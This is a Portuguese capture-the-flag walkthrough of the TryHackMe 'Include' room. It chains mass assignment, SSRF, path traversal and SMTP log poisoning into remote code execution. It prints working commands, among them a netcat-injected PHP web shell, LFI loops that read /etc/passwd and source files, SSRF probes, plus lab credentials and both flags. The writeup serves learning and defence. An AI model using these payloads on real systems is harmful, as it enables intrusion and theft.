---
layout: post
title: "Include — Mass Assignment, SSRF, LFI e SMTP Log Poisoning até RCE"
description: "Walkthrough da room Include (TryHackMe): reconhecimento com Nmap e Gobuster, login por curl, Mass Assignment no Lodash, SSRF para API interna, acesso à SysMon, Path Traversal com ffuf e SMTP Log Poisoning para encontrar um arquivo oculto."
date: 2026-12-08
categories: [writeup]
tags: [tryhackme, include, web, linux, nmap, gobuster, curl, jq, ffuf, mass-assignment, lodash, access-control, ssrf, axios, information-disclosure, path-traversal, lfi, php, smtp, postfix, log-poisoning, rce]
---

# Include — Mass Assignment, SSRF, LFI e SMTP Log Poisoning até RCE

O objetivo dessa room do **TryHackMe** era colocar em prática um pouco do que aprendi nas lições anteriores sobre pentest em aplicações web. Eu queria exercitar principalmente **Path Traversal, File Inclusion, Mass Assignment, SSRF e RCE**, além de entender melhor o funcionamento do PHP e do JavaScript.

O desafio pedia duas coisas: conseguir a flag após entrar na aplicação **SysMon** e descobrir o conteúdo de um arquivo de texto oculto em `/var/www/html`. Começamos apenas com o IP de uma VM; o restante precisava ser descoberto.

> **Aviso:** este walkthrough documenta um laboratório autorizado do TryHackMe. IPs, credenciais e flags pertencem à room.
>
> **Spoiler:** o texto inclui as duas flags.

## Técnicas exploradas

| Técnica | Onde apareceu | Resultado |
|---|---|---|
| Reconhecimento | Nmap, Gobuster e leitura de HTML | Serviços e rotas identificados |
| Mass Assignment | `/recommend-activity/:friendId`, Lodash `_.set()` | Sobrescrita de propriedades do usuário |
| Falha de autorização | Verificação `if (req.session.user.isAdmin)` | Acesso ao painel administrativo |
| SSRF | `/update-banner-image` com Axios | Requisição a `127.0.0.1:5000` e leitura da resposta |
| Credential Disclosure | API interna em JSON, convertida para Base64 | Credenciais da SysMon |
| Path Traversal | `profile.php?img=` | Leitura de arquivos fora de `uploads/` |
| LFI + SMTP Log Poisoning | `/var/log/mail.log` | Interpretação de PHP e execução de comandos |
| RCE | `system($_GET["cmd"])` | Enumeração de `/var/www/html` e segunda flag |

> **Nota:** o código JavaScript recuperado confirma **Mass Assignment**, mas não prova Prototype Pollution. Também não houve evidências de deserialização insegura ou Race Condition nessa exploração.

## Índice

1. [Reconhecimento: Nmap e Gobuster](#recon)
2. [Login pelo terminal e cookies](#login)
3. [Enumeração dos perfis e formulários](#perfis)
4. [Mass Assignment e acesso administrativo](#mass)
5. [SSRF no banner e credenciais internas](#ssrf)
6. [SysMon: login e primeira flag](#sysmon)
7. [Path Traversal: testes manuais e ffuf](#traversal)
8. [Enumeração de arquivos por LFI](#arquivos)
9. [Tentativas sem sucesso e sessão expirada](#desvios)
10. [SMTP Log Poisoning: da LFI à RCE](#poisoning)
11. [Localizando a segunda flag](#flags)
12. [Aprendizados, mitigações e referências](#aprendizados)

<a id="recon"></a>

## 1. Reconhecimento: Nmap e Gobuster

Como sempre, comecei com o básico do básico: descobrir o que estava rodando no servidor e o que eu conseguia acessar da AttackBox.

~~~bash
TARGET="<IP_ALVO>"

nmap -sV -sS -T4 -p- "$TARGET"
~~~

- `-sV` tenta identificar serviços e versões.
- `-sS` faz um SYN scan TCP.
- `-T4` utiliza um perfil de temporização mais agressivo.
- `-p-` verifica as 65.535 portas TCP.

As portas que mais chamaram a atenção foram:

| Porta | Serviço | Observação |
|---|---|---|
| `22` | SSH | Possível acesso com credenciais |
| `25` | SMTP / Postfix | Servidor de e-mail |
| `110/143/993/995` | POP3/IMAP / Dovecot | Serviços de e-mail |
| `4000` | HTTP / Node.js Express | **ReviewApp**, a aplicação principal |
| `50000` | HTTP / Apache e PHP | **SysMon**, portal de monitoramento |

Em seguida fiz enumeração de diretórios nas duas aplicações:

~~~bash
gobuster dir -u "http://$TARGET:4000/" \
  -w dir.txt -x php,txt,bak,old,zip,~,php.php -t 10

gobuster dir -u "http://$TARGET:50000/" \
  -w dir.txt -x php,txt,bak,old,zip,~,php.php -t 10
~~~

- `-u` aponta a URL.
- `-w` informa a wordlist.
- `-x` acrescenta extensões e sufixos a testar.
- `-t 10` utiliza dez threads.

Na porta 4000 apareceram `/signin` e `/signup`. Na 50000, rotas como `/login.php`, `/dashboard.php`, `/profile.php`, `/api.php`, `/uploads/` e `/templates/`.

O `/signup` retornava erro 500 e revelava um caminho interno da aplicação Express: `/home/ubuntu/include/views`. Guardei a informação, mas comecei pelo login: a própria página dizia para usar **guest/guest**.

<a id="login"></a>

## 2. Login pelo terminal e cookies

Fiz boa parte da room em duplicidade, pelo navegador e pelo terminal, só para memorizar os comandos e entender as requisições.

Primeiro, identifiquei os campos do formulário:

~~~bash
curl -sS "http://$TARGET:4000/signin" | grep -A 12 '<form'
~~~

O `grep -A 12` mostra a linha contendo `<form` e as 12 linhas seguintes. Encontrei:

~~~html
<form action="/signin" method="post">
  <input type="text" name="name">
  <input type="password" name="password">
</form>
~~~

Ou seja: `POST /signin`, com os parâmetros `name` e `password`.

Para autenticar e guardar a sessão:

~~~bash
curl -sS -i -L -c cookies.txt -b cookies.txt \
  -d "name=guest&password=guest" \
  "http://$TARGET:4000/signin"
~~~

| Opção | Função |
|---|---|
| `-sS` | Oculta a barra de progresso, mas mantém mensagens de erro |
| `-i` | Inclui os cabeçalhos HTTP na saída |
| `-L` | Segue redirecionamentos, como o `302` para `/index` |
| `-c cookies.txt` | Salva os cookies recebidos |
| `-b cookies.txt` | Envia os cookies armazenados nas próximas requisições |
| `-d` | Envia dados de formulário no corpo de um POST |

A aplicação criou uma sessão `connect.sid` e redirecionou para `/index`.

> **Dica:** `-b` e `-c` são importantes para pentests pelo terminal. O arquivo de cookies representa a sessão autenticada; não precisa refazer o login a cada requisição, enquanto a sessão estiver válida.

<a id="perfis"></a>

## 3. Enumeração dos perfis e formulários

Depois de entrar, encontrei perfis de amigos e um formulário para recomendar atividades. Salvei o HTML para facilitar a análise:

~~~bash
curl -sS -b cookies.txt "http://$TARGET:4000/index" -o index.html

grep -Eo '(href|action)="[^"]+"' index.html | sort -u
~~~

Esse `grep` merece uma explicação:

- `-E` habilita expressões regulares estendidas.
- `-o` mostra apenas o trecho que corresponde ao padrão.
- `(href|action)` procura um dos dois atributos HTML.
- `="[^"]+"` captura o valor entre aspas duplas: `[^"]` significa “qualquer caractere exceto aspas”, e `+` significa “um ou mais”.
- `sort -u` ordena e remove linhas duplicadas.

Assim, em vez de ler centenas de linhas de HTML/CSS, eu via rapidamente links e ações de formulários. É uma extração simples: não substitui um parser de HTML.

Também testei os perfis com um loop:

~~~bash
for id in 1 2 3 4; do
  echo "===== PERFIL $id ====="

  curl -sS -b cookies.txt \
    -w '\nHTTP: %{http_code}\n' \
    "http://$TARGET:4000/friend/$id" |
    grep -Ei 'HTTP:|<title|<h[1-6]|<form|<input|<textarea|review|error|unauthorized|forbidden'
done
~~~

- `for id in 1 2 3 4` percorre os IDs escolhidos.
- `-w` faz o curl imprimir o código HTTP depois do conteúdo.
- `grep -Ei` busca palavras úteis sem diferenciar maiúsculas de minúsculas.
- A expressão `<h[1-6]` cobre cabeçalhos HTML de `h1` até `h6`.

| Endpoint | Status | Perfil |
|---|---|---|
| `/friend/1` | 200 | guest |
| `/friend/2` | 200 | David |
| `/friend/3` | 200 | Marry |
| `/friend/4` | 404 | Não encontrado |

Para ver somente o formulário completo do David:

~~~bash
curl -sS -b cookies.txt "http://$TARGET:4000/friend/2" |
  sed -n '/<form action="\/recommend-activity\/2"/,/<\/form>/p'
~~~

O `sed -n` não imprime tudo: o intervalo entre os dois padrões seleciona apenas o bloco de abertura e fechamento do formulário.

~~~html
<form action="/recommend-activity/2" method="post">
  <input name="activityType">
  <input name="activityName">
</form>
~~~

Enviei uma recomendação comum para observar como a aplicação reagiria:

~~~bash
curl -sS -i -b cookies.txt \
  --data-urlencode 'activityType=Favorite Book' \
  --data-urlencode 'activityName=1984' \
  "http://$TARGET:4000/recommend-activity/2"
~~~

`--data-urlencode` codifica os valores para um formulário HTTP e, sem `-G`, já faz o curl enviar POST; portanto, `-X POST` seria redundante aqui. O `/2` identifica o destinatário.

Depois procurei o valor enviado:

~~~bash
curl -sS -b cookies.txt "http://$TARGET:4000/friend/2" |
  grep -in -C 5 '1984'
~~~

`-n` mostra os números das linhas e `-C 5` acrescenta cinco linhas de contexto antes e depois. A recomendação apareceu normalmente no perfil.

<a id="mass"></a>

## 4. Mass Assignment e acesso administrativo

Primeiro fiz um teste com uma tag HTML nos dois campos, usando `<b>TESTE</b>`. O resultado veio escapado:

~~~html
&lt;b&gt;TESTE&lt;/b&gt;
~~~

Isso significa que os caracteres `<` e `>` foram codificados como entidades HTML. O navegador exibia o texto, em vez de interpretar a tag. **Não encontrei XSS nesse ponto** — embora isso não prove que todos os campos da aplicação estejam seguros.

O que chamou a atenção foi outra coisa: as recomendações apareciam junto das propriedades do usuário, como `country` e `isAdmin`. Resolvi testar se conseguia sobrescrever uma delas:

~~~bash
curl -sS -L -b cookies.txt \
  --data-urlencode 'activityType=country' \
  --data-urlencode 'activityName=TESTE' \
  "http://$TARGET:4000/recommend-activity/2" |
  grep -in -C 2 'country:'
~~~

E funcionou: o perfil de David passou a mostrar `country: "TESTE"`. Ou seja, o campo que deveria adicionar uma recomendação também conseguia **alterar propriedades internas do objeto**.

Resolvi repetir no meu próprio perfil, o `guest`, de ID 1:

~~~bash
curl -sS -L -b cookies.txt \
  --data-urlencode 'activityType=isAdmin' \
  --data-urlencode 'activityName=true' \
  "http://$TARGET:4000/recommend-activity/1" |
  grep -in -C 3 'isAdmin'
~~~

O retorno mostrou `isAdmin: "true"`. E, ao voltar ao navegador, consegui acessar as páginas administrativas.

Só mais tarde, ao recuperar o código-fonte do Express, entendi exatamente o motivo:

~~~javascript
const { activityType, activityName } = req.body;
_.set(friend, activityType, activityName);

if (req.session.user && req.session.user.id == friendId) {
    req.session.user = friend;
}
~~~

O `_.set()`, da biblioteca Lodash, aceita o caminho da propriedade e o valor que será atribuído. Como `activityType` vinha diretamente do formulário, pude escolher `isAdmin` e sobrescrevê-lo.

A aplicação também autorizava o acesso assim:

~~~javascript
if (req.session.user.isAdmin) {
    res.render("settings", { user: req.session.user, globalSettings });
}
~~~

O problema: `"true"` é uma **string**, não um booleano. No JavaScript, strings não vazias são *truthy*, então passam em um `if` simples. Uma verificação estrita como `req.session.user.isAdmin === true` não aceitaria essa string.

**Resultado: Mass Assignment com elevação de privilégios.** A função `_.set()` também merece atenção em análises de Prototype Pollution, mas não comprovei essa outra vulnerabilidade na room.

<a id="ssrf"></a>

## 5. SSRF no banner e credenciais internas

Como admin, desbloqueei uma página com exemplos de APIs internas. Um deles era:

~~~http
GET http://127.0.0.1:5000/getAllAdmins101099991 HTTP/1.1
~~~

Mas `127.0.0.1` é o *localhost* **do servidor onde a requisição roda**. Uma requisição feita pela minha AttackBox ao próprio `127.0.0.1` não chegaria à API interna do alvo.

Na página `/admin/settings` encontrei um formulário:

~~~html
<form action="/update-banner-image" method="post">
  <input type="text" name="url"
         value="https://preview.ibb.co/hB9WHn/background.jpg">
</form>
~~~

Parecia uma funcionalidade de trocar a imagem do banner. **Não era upload de arquivo:** eu fornecia uma URL para a aplicação buscar. Isso levantou a hipótese de **SSRF (Server-Side Request Forgery)**.

### Confirmando se o servidor fazia a requisição

Na AttackBox iniciei um servidor HTTP de teste:

~~~bash
python3 -m http.server 8000 --bind 0.0.0.0
~~~

- `-m http.server` inicia um servidor HTTP simples do Python.
- `8000` é a porta de escuta.
- `--bind 0.0.0.0` permite conexões nas interfaces disponíveis da AttackBox.

Em outro terminal, enviei o endereço da minha AttackBox:

~~~bash
ATTACKER="<IP_ATTACKBOX>"

curl -sS -i -b cookies.txt \
  --data-urlencode "url=http://$ATTACKER:8000/probe" \
  "http://$TARGET:4000/update-banner-image"
~~~

O Express retornou `500`, mas no terminal do servidor Python apareceu:

~~~text
10.67.187.145 - - "GET /probe HTTP/1.1" 404 -
~~~

O `404` era esperado, pois eu não tinha criado o arquivo `/probe`. O ponto importante foi **a conexão partindo do IP do alvo**, sem precisar abrir aquele endereço no navegador. **SSRF confirmada.**

Agora usei a URL interna:

~~~bash
curl -sS -i -b cookies.txt \
  --data-urlencode 'url=http://127.0.0.1:5000/getAllAdmins101099991' \
  "http://$TARGET:4000/update-banner-image"
~~~

Dessa vez a aplicação redirecionou para `/admin/settings`. A página passou a exibir um `data:application/json;...;base64,...` no campo do banner.

Para recuperar e decodificar pelo terminal:

~~~bash
curl -sS -b cookies.txt "http://$TARGET:4000/admin/settings" |
  sed -n 's/.*base64,\([^<]*\).*/\1/p' |
  head -n 1 |
  tr -d '[:space:]' |
  base64 -d |
  python3 -m json.tool
~~~

- `sed` extrai o trecho depois de `base64,` e antes da tag HTML seguinte.
- `head -n 1` seleciona a primeira ocorrência.
- `tr -d '[:space:]'` remove espaços e quebras de linha, evitando o erro `base64: invalid input` que apareceu no meu primeiro teste.
- `base64 -d` decodifica os bytes.
- `python3 -m json.tool` formata o JSON.

A resposta continha credenciais administrativas das duas aplicações, incluindo **SysMon: `administrator`**.

Depois recuperamos o `app.js` e confirmamos como a SSRF funcionava:

~~~javascript
const response = await axios({
  method: "get",
  url: url,
  responseType: "arraybuffer",
});

const base64Data = Buffer.from(response.data, "binary").toString("base64");
globalSettings.bannerImage =
  `data:${response.headers["content-type"]};base64,${base64Data}`;
~~~

O backend fazia um GET para a URL recebida, convertia o conteúdo (mesmo JSON) para Base64 e o armazenava como imagem do banner. **Base64 é codificação, não criptografia.**

<a id="sysmon"></a>

## 6. SysMon: login e primeira flag

Fui para a porta 50000. O HTML de `/login.php` mostrava dois campos, `username` e `password`. Usei as credenciais encontradas e salvei a nova sessão em outro arquivo:

~~~bash
curl -sS -L -c cadmin.txt -b cadmin.txt \
  --data-urlencode 'username=administrator' \
  --data-urlencode 'password=S$9$qk6d#**LQU' \
  "http://$TARGET:50000/login.php"
~~~

Aqui usei aspas simples na senha porque ela contém caracteres `$` que o Bash tentaria expandir dentro de aspas duplas.

A SysMon autenticou e exibiu:

~~~text
Welcome, administrator!
THM{!50_55Rf_1S_d_k3Y??!}
~~~

**Primeira flag obtida.**

No dashboard também encontrei:

~~~html
<img src="profile.php?img=profile.png">
~~~

O endpoint `/profile.php` recebia o nome da imagem pelo parâmetro `img` e buscava `profile.png` em `/uploads/`. Não havia um formulário de upload de foto nessa tela; o interessante era **a leitura de arquivo indicada por `img`**.

<a id="traversal"></a>

## 7. Path Traversal: testes manuais e ffuf

Sem o parâmetro `img`, `profile.php` mostrava `No data received`. Com `img=profile.png`, devolvia um PNG válido de 7.180 bytes. Com caminhos inválidos, respondia `200 OK` com **zero bytes**.

Testei algumas variações em loop:

~~~bash
for img in \
  "profile.png" \
  "../uploads/profile.png" \
  "../../uploads/profile.png" \
  "/etc/passwd"
do
  echo "===== $img ====="

  curl -sS -b cadmin.txt -G \
    --data-urlencode "img=$img" \
    -o /tmp/profile-test.bin \
    -w 'HTTP: %{http_code} | Bytes: %{size_download} | Tipo: %{content_type}\n' \
    "http://$TARGET:50000/profile.php"

  file -b /tmp/profile-test.bin
done
~~~

- `-G` faz o curl acrescentar os dados como parâmetros de **GET** na URL.
- `--data-urlencode` codifica caracteres como `/` no valor de `img`.
- `-o` salva o corpo da resposta para não despejar uma imagem binária no terminal.
- `-w` mostra status, tamanho e tipo de conteúdo.
- `file -b` tenta identificar o conteúdo baixado pelos próprios bytes.

Os caminhos com `../` retornavam vazio. `./profile.png` e `././profile.png` funcionavam, mas isso só demonstrava que caminhos relativos simples eram aceitos.

Resolvi então usar o **ffuf** com uma lista de payloads LFI:

~~~bash
ffuf \
  -u "http://$TARGET:50000/profile.php?img=FUZZ" \
  -w /usr/share/seclists/Fuzzing/LFI/LFI-Jhaddix.txt \
  -b "PHPSESSID=$(awk '$6==\"PHPSESSID\" {print $7}' cadmin.txt)" \
  -mc all -fs 0 -t 5 -rate 10 \
  -o lfi.json -of json
~~~

- `FUZZ` é substituído pelos payloads da wordlist.
- `-b` envia o cookie PHP autenticado.
- `-mc all` considera todos os status HTTP.
- `-fs 0` descarta respostas com tamanho zero.
- `-t 5` e `-rate 10` limitam concorrência e taxa.
- `-o` e `-of json` salvam a análise em JSON.

### Analisando o resultado com jq

~~~bash
jq '.results | length' lfi.json

jq -r '.results[] | [.status, .length, .url] | @tsv' lfi.json |
  sort -k2,2nr |
  head -30
~~~

O primeiro comando contou **37 resultados**.

No segundo:

- `.results[]` percorre cada resultado do array JSON.
- `[.status, .length, .url]` seleciona código HTTP, tamanho do corpo e URL.
- `@tsv` transforma os três campos em colunas separadas por tabulação.
- `-r` imprime texto sem aspas JSON adicionais.
- `sort -k2,2nr` ordena pela **segunda coluna**, numericamente (`n`) e de forma decrescente (`r`).
- `head -30` mostra apenas os 30 primeiros.

Alguns resultados eram `400` com 324 bytes, mas vários eram **`200` com 2.231 bytes**, todos usando uma sequência de `....//` para chegar a `/etc/passwd`.

Peguei uma das URLs válidas, com a menor quantidade de repetições que tinha observado, e confirmei com curl:

~~~bash
PREFIX=$(printf '....//%.0s' {1..10})

curl -sS -b cadmin.txt -G \
  --data-urlencode "img=${PREFIX}etc/passwd" \
  "http://$TARGET:50000/profile.php" |
  head -n 3
~~~

A resposta começou com:

~~~text
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
~~~

**Path Traversal confirmado.** Agora conseguia acessar arquivos fora do diretório das imagens.

### Por que `....//` funcionou?

Uma hipótese é que o código removesse literalmente `../` apenas uma vez, permitindo que `....//` virasse `../` depois da substituição. Mas **não recuperei o código de `profile.php` para provar essa implementação**. O que confirmei foi o bypass na prática; não o algoritmo exato da sanitização.

<a id="arquivos"></a>

## 8. Enumeração de arquivos por LFI

Como precisava entender melhor a máquina, montei uma enumeração de caminhos conhecidos e salvei os resultados.

~~~bash
mkdir -p loot/lfi
PREFIX=$(printf '....//%.0s' {1..10})

while IFS= read -r path; do
  [[ -z "$path" || "$path" == \#* ]] && continue

  output="loot/lfi/${path//\//_}"

  curl -sS -b cadmin.txt -G \
    --data-urlencode "img=${PREFIX}${path}" \
    "http://$TARGET:50000/profile.php" \
    -o "$output"

  bytes=$(stat -c%s "$output")

  if (( bytes > 0 )); then
    printf '[FOUND] %-55s %s bytes\n' "$path" "$bytes"
  else
    rm -f "$output"
  fi
done <<'EOF'
etc/passwd
etc/hosts
etc/hostname
etc/os-release
proc/self/cmdline
proc/self/status
etc/apache2/apache2.conf
etc/apache2/sites-enabled/000-default.conf
var/www/html/index.php
var/www/html/login.php
var/www/html/auth.php
var/www/html/api.php
var/www/html/profile.php
var/www/html/dashboard.php
var/www/html/config.php
var/www/html/.env
var/www/html/templates/header.php
var/www/html/templates/footer.php
home/ubuntu/include/app.js
home/ubuntu/include/package.json
EOF
~~~

**Como funciona esse script:**

1. `mkdir -p` cria a pasta de saída.
2. `printf '....//%.0s' {1..10}` gera dez repetições do bypass, guardadas em `PREFIX`. É mais prático do que escrever o caminho inteiro toda hora.
3. `while IFS= read -r path` lê uma linha por vez, preservando espaços e barras invertidas.
4. `[[ -z ... || ... == \#* ]] && continue` ignora linhas vazias ou comentários.
5. `${path//\//_}` substitui as barras do caminho por `_` para criar nomes de arquivos locais simples.
6. `curl -G --data-urlencode` acrescenta `img=...` à URL e salva o resultado.
7. `stat -c%s` mede os bytes. Se for zero, `rm -f` apaga a saída.
8. `done <<'EOF'` fornece a lista de caminhos como entrada do loop. O **segundo `EOF`** marca o fim da lista; as aspas no primeiro impedem a expansão de variáveis dentro dela.

> **Dica:** `[FOUND]` significa que houve resposta não vazia. É preciso conferir o conteúdo — não basta o status `200`. Os nomes da lista são arquivos conhecidos de Linux, Apache e aplicações web; não foram todos descobertos em `/etc/passwd`.

Consegui recuperar configurações do Apache, dados de `/proc/self/` e também:

~~~text
/home/ubuntu/include/app.js
/home/ubuntu/include/package.json
/var/www/html/index.php
/var/www/html/login.php
/var/www/html/dashboard.php
~~~

Para analisar:

~~~bash
ls -lh loot/lfi/
file loot/lfi/*

grep -niE 'password|secret|include|readfile|str_replace|file_get_contents' \
  loot/lfi/* 2>/dev/null
~~~

O `grep -n` mostra a linha; `-i` ignora caixa; `-E` habilita alternativas com `|`; `2>/dev/null` oculta mensagens de erro.

O arquivo `app.js` revelou o `_.set()` e o fluxo do Axios que expliquei antes. Também havia senhas em texto puro dos usuários `guest`, `David` e `Marry` e um `hashPassword()` que apenas retornava a senha original — uma implementação insegura.

Já os arquivos `.php` retornaram HTML processado, e não o código PHP original. Aquilo foi uma pista importante: **talvez o arquivo estivesse sendo incluído e interpretado**, em vez de apenas lido como bytes. A confirmação veio mais tarde, no Log Poisoning.

<a id="desvios"></a>

## 9. Tentativas sem sucesso e sessão expirada

Aqui perdi alguns minutos andando em círculos, kkk. Tentei nomes de arquivos `.txt` com wordlists, reaproveitamento de senhas no SSH e autenticação nos serviços POP3/IMAP, mas nada disso levou à segunda flag.

Havia outro problema: alguns pedidos a `profile.php` passaram a retornar **zero bytes**. Eu estava interpretando como bloqueio de arquivo, até perceber que a **sessão da SysMon tinha expirado**. Em uma nova tentativa, vi `HTTP 302`, que apontava para o login.

Refiz a autenticação:

~~~bash
curl -sS -i -L \
  -c cadmin.txt -b cadmin.txt \
  --data-urlencode 'username=administrator' \
  --data-urlencode 'password=S$9$qk6d#**LQU' \
  "http://$TARGET:50000/login.php" \
  -o /dev/null \
  -w 'HTTP final: %{http_code} | URL final: %{url_effective}\n'
~~~

Confirmei o dashboard:

~~~bash
curl -sS -b cadmin.txt "http://$TARGET:50000/dashboard.php" |
  grep -i 'Welcome, administrator'
~~~

E validei de novo a LFI usando `/etc/passwd`. Voltou a funcionar.

**Aprendizado:** antes de concluir que um payload falhou, confira `HTTP 302`, `Location`, cookies e a sessão. Às vezes o problema não é o exploit: é a autenticação.

Depois de lembrar das aulas de File Inclusion e dos serviços SMTP encontrados com Nmap, resolvi voltar à ideia de **Log Poisoning**.

<a id="poisoning"></a>

## 10. SMTP Log Poisoning: da LFI à RCE

**Log Poisoning** é inserir conteúdo controlado por nós em um arquivo de log e, com outra falha — aqui, a LFI —, fazer a aplicação **interpretar** esse conteúdo como código.

A sequência era:

~~~text
Atacante → SMTP :25 → Postfix grava no mail.log
                                   |
                                   v
                 profile.php inclui mail.log via LFI
                                   |
                                   v
                       PHP interpreta o payload
                                   |
                                   v
                            RCE (www-data)
~~~

### 10.1 Por que o primeiro teste não funcionou?

Primeiro tentei o log de acesso do Apache, colocando PHP no `User-Agent`:

~~~bash
curl -sS -A '<?php echo "THM_RCE_OK_726"; ?>' \
  "http://$TARGET:50000/index.php" -o /dev/null
~~~

Depois tentei incluir `/var/log/apache2/access.log` por `profile.php`, mas não obtive o conteúdo.

A configuração do Apache indicava `CustomLog .../access.log combined`, que registra o `User-Agent`. Porém, **não confirmamos a leitura desse log**. E a sessão expirada ainda confundiu alguns testes; não dá para afirmar que a causa tenha sido somente permissão de leitura.

### 10.2 Lendo o log do Postfix

O SMTP já tinha sido identificado na porta 25, com o serviço **Postfix**. Ele não é PHP: é um servidor de e-mail. Ao receber comandos SMTP, registra eventos em logs, normalmente sob `/var/log/`.

Com a sessão renovada, testei:

~~~bash
PREFIX=$(printf '....//%.0s' {1..10})

curl -sS -b cadmin.txt -G \
  --data-urlencode "img=${PREFIX}var/log/mail.log" \
  "http://$TARGET:50000/profile.php" \
  -o /tmp/mail.log \
  -w 'HTTP: %{http_code} | Bytes: %{size_download}\n'

tail -n 5 /tmp/mail.log
~~~

Dessa vez foram **232.143 bytes**. O `mail.log` estava acessível! Agora faltava saber se eu conseguia registrar um marcador meu e fazê-lo executar ao incluir o arquivo.

### 10.3 Enviando PHP para o SMTP

Primeiro enviei um teste inofensivo:

~~~bash
printf 'EHLO lab.local\r\nMAIL FROM: <?php echo "THM_RCE_TEST_726"; ?>\r\nQUIT\r\n' |
  nc -w 5 "$TARGET" 25
~~~

Vamos por partes:

- `printf` monta exatamente o texto enviado ao servidor.
- `\r\n` é a quebra de linha do protocolo SMTP.
- `EHLO lab.local` apresenta o cliente e solicita as capacidades SMTP. `lab.local` é só o nome de apresentação escolhido para o teste.
- `MAIL FROM:` normalmente informa o endereço do remetente. Em vez de um endereço válido, enviei código PHP.
- `QUIT` encerra a conversa.
- `|` passa a saída do `printf` ao Netcat.
- `nc -w 5 "$TARGET" 25` abre a conexão TCP na porta 25 com timeout de cinco segundos.

O Postfix respondeu:

~~~text
501 5.1.7 Bad sender address syntax
~~~

Era esperado: o remetente não tinha sintaxe de e-mail. **Isso não impediu o Postfix de registrar o comando inválido.**

Verifiquei o registro incluindo o log:

~~~bash
curl -sS -b cadmin.txt -G \
  --data-urlencode "img=${PREFIX}var/log/mail.log" \
  "http://$TARGET:50000/profile.php" \
  -o /tmp/poison-test.txt

grep -an -C 2 'THM_RCE_TEST_726' /tmp/poison-test.txt
~~~

O `grep -a` trata a saída como texto, `-n` mostra a linha e `-C 2` traz duas linhas de contexto. O log devolvido continha `MAIL FROM: THM_RCE_TEST_726`, **sem as tags `<?php ... ?>`**.

Isso foi a evidência de que o PHP havia interpretado o código durante a inclusão. O Postfix **não executou** o PHP: apenas armazenou o texto. A execução aconteceu quando `profile.php` carregou o log.

### 10.4 Entendendo a diferença entre ler e incluir

Uma aplicação que fizesse apenas:

~~~php
readfile("/var/log/mail.log");
~~~

devolveria o código PHP como texto. Já uma aplicação que faz algo equivalente a:

~~~php
include("/var/log/mail.log");
~~~

pode interpretar trechos `<?php ... ?>` dentro do arquivo incluído, mesmo que sua extensão seja `.log`.

> **Importante:** `include()` aqui representa o comportamento demonstrado. Não recuperei o código-fonte de `profile.php` para confirmar a função exata utilizada.

### 10.5 Do marcador ao comando `id`

Depois enviei ao SMTP o payload que lê o parâmetro `cmd` da requisição HTTP:

~~~bash
printf 'EHLO lab.local\r\nMAIL FROM: <?php system($_GET["cmd"]); ?>\r\nQUIT\r\n' |
  nc -w 5 "$TARGET" 25
~~~

O código é:

~~~php
<?php system($_GET["cmd"]); ?>
~~~

- `$_GET["cmd"]` acessa o parâmetro chamado `cmd` da **requisição HTTP atual**.
- `system()` executa esse valor como comando do sistema operacional e imprime a saída.

**Não é o Postfix que lê `cmd`.** O payload só fica guardado no log. Quando `profile.php` inclui esse arquivo, o código PHP passa a ter acesso aos parâmetros GET recebidos por `profile.php`.

Fiz então:

~~~bash
curl -sS -b cadmin.txt -G \
  --data-urlencode "img=${PREFIX}var/log/mail.log" \
  --data-urlencode "cmd=id" \
  "http://$TARGET:50000/profile.php" |
  grep -a 'uid='
~~~

Os dois parâmetros pertencem à **mesma URL**:

~~~text
profile.php?img=....//.../var/log/mail.log&cmd=id
~~~

- `?` inicia os parâmetros.
- `&` separa `img` de `cmd`.
- `img` escolhe o arquivo incluído.
- `cmd` fornece o comando a `system($_GET["cmd"])`.

É **`&cmd=id`**, não um segundo `?cmd=id`.

A resposta confirmou:

~~~text
uid=33(www-data) gid=33(www-data) groups=33(www-data),4(adm),27(sudo)
~~~

**RCE confirmada**, executando como `www-data`.

<a id="flags"></a>

## 11. Localizando a segunda flag

A segunda pergunta da room era encontrar o conteúdo de um arquivo de texto oculto em `/var/www/html`. Eu tinha Path Traversal, mas não sabia o nome desse arquivo. As wordlists não resolveram.

Agora, com execução de comandos, podia listar a pasta diretamente:

~~~bash
curl -sS -b cadmin.txt -G \
  --data-urlencode "img=${PREFIX}var/log/mail.log" \
  --data-urlencode 'cmd=find /var/www/html -maxdepth 1 -type f -printf "%f\n"' \
  "http://$TARGET:50000/profile.php" |
  tail -n 35
~~~

- `find /var/www/html` percorre o diretório indicado.
- `-maxdepth 1` limita a busca ao próprio diretório, sem descer em subpastas.
- `-type f` seleciona arquivos comuns.
- `-printf "%f\n"` mostra somente o nome de cada arquivo.
- `tail -n 35` limita as linhas exibidas. Como a resposta também trazia registros antigos do log, procurei visualmente a saída do comando.

Entre os arquivos apareceu:

~~~text
505eb0fb8a9f32853b4d955e1f9123ea.txt
~~~

A dica falava em *hidden text file*, mas o arquivo **não começava com ponto** (não era um dotfile do Linux). O nome era uma sequência hexadecimal que não seria fácil adivinhar.

Com o nome identificado, nem precisava mais executar comandos. Usei a LFI que já funcionava:

~~~bash
curl -sS -b cadmin.txt -G \
  --data-urlencode "img=${PREFIX}var/www/html/505eb0fb8a9f32853b4d955e1f9123ea.txt" \
  "http://$TARGET:50000/profile.php"
~~~

Resposta:

~~~text
THM{505eb0fb8a9f32853b4d955e1f9123ea}
~~~

**Segunda flag obtida, room concluída!**

<a id="aprendizados"></a>

## 12. Aprendizados, mitigações e referências

O que mais gostei nessa room foi perceber que cada vulnerabilidade resolveu um problema diferente:

1. **Mass Assignment:** alterei o atributo `isAdmin` pelo próprio formulário da aplicação.
2. **Falha de autorização:** o JavaScript aceitou a string `"true"` como valor verdadeiro.
3. **SSRF:** fiz o backend buscar uma API que só ele conseguia alcançar em `127.0.0.1`.
4. **Path Traversal / LFI:** usei um parâmetro de imagem para incluir outros arquivos do sistema.
5. **SMTP Log Poisoning:** gravei PHP em um log e usei a inclusão para executá-lo.
6. **RCE:** executei `find`, descobri o arquivo desconhecido e recuperei a flag.

Também ficaram algumas dicas práticas para os próximos pentests:

- **Confira a sessão antes de repetir payloads.** `302` para o login pode fazer uma vulnerabilidade conhecida parecer que parou de funcionar.
- **Olhe o tamanho e o conteúdo da resposta.** `200 OK` com zero bytes não prova leitura de arquivo.
- **Evite só adivinhar nomes.** Path Traversal lê um caminho conhecido, mas não é um `ls` remoto. Se o nome for imprevisível, procure outro meio de enumeração.
- **Não confunda Base64 com proteção.** Uma Data URL pode expor informações sensíveis.
- **Não confunda leitura de arquivo com execução.** A RCE só apareceu quando o PHP interpretou o conteúdo contaminado do `mail.log`.

### Como evitar essas falhas

| Problema | Medida defensiva |
|---|---|
